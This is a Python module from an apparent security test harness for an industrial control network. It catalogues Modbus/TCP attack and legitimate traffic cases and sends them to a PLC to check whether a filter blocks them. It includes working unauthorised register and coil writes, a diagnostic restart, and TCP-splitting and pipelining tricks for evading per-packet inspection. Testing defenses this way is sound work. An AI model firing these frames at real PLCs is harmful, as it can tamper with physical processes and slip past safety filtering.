"""Attack / legitimate-traffic catalogue.  Every attempt uses a fresh TCP connection and a unique MBAP
transaction id (tid) so that the PLC journal can be joined to the attempt (ground truth).

goal = 'execute' : success iff the PLC journal shows the state-changing request was EXECUTED
goal = 'reach'   : success iff the PLC journal shows the anomalous frame REACHED the PLC
goal = 'ok'      : (legitimate traffic) success iff a normal (non-exception) response was received
"""
import socket, struct, time
from . import modbus as M

UNIT = 1


def _pipe(tid):   # read + write in ONE TCP segment
    return [M.adu(tid, UNIT, M.pdu_read(3, 0, 1)) + M.adu(tid + 1, UNIT, M.pdu_write_single(6, 150, 0xBEEF))]


def _split(tid, cuts, gap):
    f = M.adu(tid, UNIT, M.pdu_write_single(6, 151, 0xDEAD))
    parts, prev = [], 0
    for c in cuts + [len(f)]:
        parts.append(f[prev:c]); prev = c
    return parts, gap


# name: (category, goal, role, builder(tid) -> (chunks, gap_seconds, n_responses_expected))
CATALOG = {
    # --- direct unauthorised writes -------------------------------------------------------
    "W_FC05_WriteSingleCoil":     ("direct_write", "execute", "attacker", lambda t: ([M.adu(t, UNIT, M.pdu_write_single(5, 120, 0xFF00))], 0, 1)),
    "W_FC06_WriteSingleRegister": ("direct_write", "execute", "attacker", lambda t: ([M.adu(t, UNIT, M.pdu_write_single(6, 0, 0))], 0, 1)),
    "W_FC15_WriteMultiCoils":     ("direct_write", "execute", "attacker", lambda t: ([M.adu(t, UNIT, M.pdu_write_multi_coils(130, [1] * 8))], 0, 1)),
    "W_FC16_WriteMultiRegs":      ("direct_write", "execute", "attacker", lambda t: ([M.adu(t, UNIT, M.pdu_write_multi_regs(140, [1, 2, 3, 4]))], 0, 1)),
    "W_FC22_MaskWrite":           ("direct_write", "execute", "attacker", lambda t: ([M.adu(t, UNIT, M.pdu_mask_write(160, 0x00FF, 0xFF00))], 0, 1)),
    "W_FC23_ReadWriteMulti":      ("direct_write", "execute", "attacker", lambda t: ([M.adu(t, UNIT, M.pdu_read_write(0, 2, 170, [7, 7]))], 0, 1)),
    "D_FC08_DiagRestartComms":    ("direct_write", "execute", "attacker", lambda t: ([M.adu(t, UNIT, M.pdu_diag(1, 0))], 0, 1)),
    # --- evasion of per-packet inspection (payload = FC6 write) --------------------------
    "EV_SplitAfterMBAP":          ("evasion", "execute", "attacker", lambda t: (*_split(t, [7], 0.05), 1)),
    "EV_SplitByteByByte":         ("evasion", "execute", "attacker", lambda t: (*_split(t, list(range(1, 12)), 0.004), 1)),
    "EV_PipelinedReadThenWrite":  ("evasion", "execute", "attacker", lambda t: (_pipe(t), 0, 2)),
    # --- protocol anomalies (must be stopped by validation, success = frame reaches PLC) -
    "AN_ProtocolIdNonZero":       ("anomaly", "reach", "attacker", lambda t: ([M.adu(t, UNIT, M.pdu_read(3, 0, 1), pid=0x0001)], 0, 1)),
    "AN_LengthOversize":          ("anomaly", "reach", "attacker", lambda t: ([M.adu(t, UNIT, M.pdu_read(3, 0, 1), length=300)], 0, 0)),
    "AN_QuantityOverSpec":        ("anomaly", "reach", "attacker", lambda t: ([M.adu(t, UNIT, M.pdu_read(3, 0, 2000))], 0, 1)),
    "AN_OutOfPolicyAddress":      ("anomaly", "reach", "attacker", lambda t: ([M.adu(t, UNIT, M.pdu_read(3, 5000, 10))], 0, 1)),
    "AN_UnknownFC_0x5A":          ("anomaly", "reach", "attacker", lambda t: ([M.adu(t, UNIT, bytes([0x5A, 0, 0, 0, 1]))], 0, 1)),
    # --- legitimate monitoring (SCADA master) -------------------------------------------
    "L_FC01_ReadCoils":           ("legit_read", "ok", "scada", lambda t: ([M.adu(t, UNIT, M.pdu_read(1, 0, 16))], 0, 1)),
    "L_FC02_ReadDiscrete":        ("legit_read", "ok", "scada", lambda t: ([M.adu(t, UNIT, M.pdu_read(2, 0, 16))], 0, 1)),
    "L_FC03_ReadHolding":         ("legit_read", "ok", "scada", lambda t: ([M.adu(t, UNIT, M.pdu_read(3, 0, 10))], 0, 1)),
    "L_FC04_ReadInput":           ("legit_read", "ok", "scada", lambda t: ([M.adu(t, UNIT, M.pdu_read(4, 0, 10))], 0, 1)),
    # --- authorised engineering writes (engineering workstation) ------------------------
    "A_FC06_EngWriteRegister":    ("auth_write", "ok", "engws", lambda t: ([M.adu(t, UNIT, M.pdu_write_single(6, 10, 600))], 0, 1)),
    "A_FC16_EngWriteRegisters":   ("auth_write", "ok", "engws", lambda t: ([M.adu(t, UNIT, M.pdu_write_multi_regs(20, [1, 2, 3, 4]))], 0, 1)),
}
TID_BASE = {"attacker": 1000, "scada": 20000, "engws": 40000}


def _recv_n(sock, n_frames):
    """Receive n response frames; return classification of the LAST one."""
    last = None
    for _ in range(n_frames):
        hdr = b""
        while len(hdr) < 7:
            d = sock.recv(7 - len(hdr))
            if not d: return "reset", None
            hdr += d
        length = struct.unpack(">H", hdr[4:6])[0]
        body = b""
        while len(body) < length - 1:
            d = sock.recv(length - 1 - len(body))
            if not d: return "reset", None
            body += d
        last = body
    if last is None: return "no_response_expected", None
    fc = last[0]
    return ("ok" if fc < 0x80 else "exception_%d" % last[1]), last


def attempt(name, tid, target, src_ip=None, timeout=1.0):
    cat, goal, role, build = CATALOG[name]
    chunks, gap, nresp = build(tid)
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
    s.settimeout(timeout)
    t0 = time.perf_counter()
    try:
        if src_ip: s.bind((src_ip, 0))
        s.connect(target)
        for i, c in enumerate(chunks):
            s.sendall(c)
            if gap and i < len(chunks) - 1: time.sleep(gap)
        if nresp == 0:
            time.sleep(0.15)                       # let the PLC process / close
            try:
                d = s.recv(1); outcome = "reset" if not d else "ok"
            except socket.timeout: outcome = "timeout"
            except OSError: outcome = "reset"
        else:
            try: outcome, _ = _recv_n(s, nresp)
            except socket.timeout: outcome = "timeout"
            except OSError: outcome = "reset"
    except OSError as e:
        outcome = "connect_error"
    finally:
        try: s.close()
        except OSError: pass
    return outcome, (time.perf_counter() - t0) * 1000.0
